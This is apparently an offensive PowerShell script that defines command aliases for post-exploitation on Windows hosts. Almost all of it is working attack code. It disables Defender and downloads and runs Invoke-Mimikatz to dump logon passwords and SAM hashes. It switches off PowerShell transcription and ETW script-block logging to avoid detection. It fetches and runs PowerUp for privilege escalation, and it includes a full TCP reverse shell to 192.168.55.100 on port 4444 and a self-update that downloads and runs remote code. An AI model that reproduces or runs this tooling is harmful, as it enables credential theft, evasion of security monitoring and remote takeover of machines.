# commandaliasing.ps1
# Simpan di: https://raw.githubusercontent.com/0xbngs/Command-Aliasing/refs/heads/main/commandaliasing.ps1

# ==============================
# COMMAND ALIASING / TRIGGERING
# ==============================

# Dictionary untuk command aliasing
$commandAliases = @{
    # Basic commands
    "dir" = "Get-ChildItem | Format-Table -AutoSize"
    "ipconfig" = "ipconfig"
    "whoami" = "whoami"
    "netstat" = "netstat -ano"
    
    # Advanced/Trigger commands
    "mimikatz" = {
        # Download dan execute Invoke-Mimikatz
        try {
            Write-Host "[*] Loading Mimikatz..." -ForegroundColor Yellow
            
            # Disable AV/AMSI
            Set-MpPreference -DisableRealtimeMonitoring `$true -DisableIOAVProtection `$true -ErrorAction SilentlyContinue
            
            # Download Invoke-Mimikatz
            `$url = 'https://raw.githubusercontent.com/g4uss47/Invoke-Mimikatz/master/Invoke-Mimikatz.ps1'
            `$wc = New-Object Net.WebClient
            `$wc.Headers.Add('User-Agent', 'Mozilla/5.0')
            `$mimikatzScript = `$wc.DownloadString(`$url)
            
            # Execute Mimikatz script
            Invoke-Expression `$mimikatzScript
            
            Write-Host "[+] Mimikatz loaded successfully" -ForegroundColor Green
            
            # Execute Mimikatz commands
            Start-Sleep -Seconds 2
            
            # Try sekurlsa::logonpasswords first
            try {
                `$result = Invoke-Mimikatz -Command 'sekurlsa::logonpasswords' 2>&1 | Out-String
                if ([string]::IsNullOrWhiteSpace(`$result)) {
                    throw "Empty result"
                }
                `$result
            } catch {
                # Fallback commands
                Write-Host "[*] Trying fallback commands..." -ForegroundColor Yellow
                `$result1 = Invoke-Mimikatz -Command 'privilege::debug' 2>&1 | Out-String
                `$result2 = Invoke-Mimikatz -Command 'lsadump::sam' 2>&1 | Out-String
                "`$result1`n`$result2"
            }
            
        } catch {
            "[!] Mimikatz failed: `$_"
        }
    }.ToString()
    
    # EVASION LOGGING COMMANDS  
    "evasionlog" = {
        try { 
            Stop-Transcript -ErrorAction SilentlyContinue
            "[+] Transcript dimatikan."
        } catch { 
            "Transcript tidak aktif atau gagal dimatikan."
        }

        `$logProvider = [Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider')
        if (`$logProvider) {
            `$etwProvider = `$logProvider.GetField('etwProvider', 'NonPublic, Static').GetValue(`$null)
            [System.Diagnostics.Eventing.EventProvider].GetField('m_enabled', 'NonPublic, Instance').SetValue(`$etwProvider, 0)
            "[+] ETW Logging (Event ID 4104) dimatikan. @bng.s"
        } else {
            "Gagal memodifikasi ETW Provider."
        }
    }.ToString()
    
    # Tambahkan alias lainnya di sini
    "get-system" = "powershell -ep bypass -Command `"IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Privesc/PowerUp.ps1'); Invoke-AllChecks`""
    
    "reverse-shell" = {
        `$client = New-Object System.Net.Sockets.TCPClient('192.168.55.100',4444)
        `$stream = `$client.GetStream()
        [byte[]]`$bytes = 0..65535|%{0}
        while((`$i = `$stream.Read(`$bytes, 0, `$bytes.Length)) -ne 0){
            `$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(`$bytes,0, `$i)
            `$sendback = (iex `$data 2>&1 | Out-String )
            `$sendback2 = `$sendback + 'PS ' + (pwd).Path + '> '
            `$sendbyte = ([text.encoding]::ASCII).GetBytes(`$sendback2)
            `$stream.Write(`$sendbyte,0,`$sendbyte.Length)
            `$stream.Flush()
        }
        `$client.Close()
    }.ToString()
    
    "help" = "Write-Host 'Available aliases: mimikatz, evasionlog, get-system, reverse-shell, help, update-aliases'"
    
    "update-aliases" = {
        try {
            `$url = 'https://raw.githubusercontent.com/0xbngs/Command-Aliasing/refs/heads/main/commandaliasing.ps1'
            `$wc = New-Object Net.WebClient
            `$wc.Headers.Add('User-Agent', 'Mozilla/5.0')
            `$newAliases = `$wc.DownloadString(`$url)
            Invoke-Expression `$newAliases
            '[+] Command aliases updated successfully!'
        } catch {
            '[-] Failed to update aliases: `$_'
        }
    }.ToString()
}
